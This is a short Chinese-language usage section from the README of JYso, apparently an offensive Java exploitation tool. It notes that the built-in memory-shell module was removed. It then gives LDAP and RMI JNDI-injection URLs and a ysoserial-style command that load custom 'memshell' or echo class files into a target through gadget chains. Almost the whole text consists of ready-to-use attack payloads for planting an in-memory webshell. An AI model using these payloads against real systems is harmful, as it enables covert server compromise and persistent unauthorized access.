# 注意

原内存马模块已被删除，可通过别的工具生成class文件，或者自定义自己的回显类来调用

# 使用说明

```
ldap://127.0.0.1:1389/ELProcessor/M-LF-~/.JYso/memshell.class
```

```
rmi://127.0.0.1:1099/basic/M-LF-Echo.class
```

+ ysoserial
  LF- 后面指定class的绝对路径或相对路径即可
```
java -jar JYso-[version].jar -y -g [Gadget] -p "LF-~/.JYso/memshell.class"
```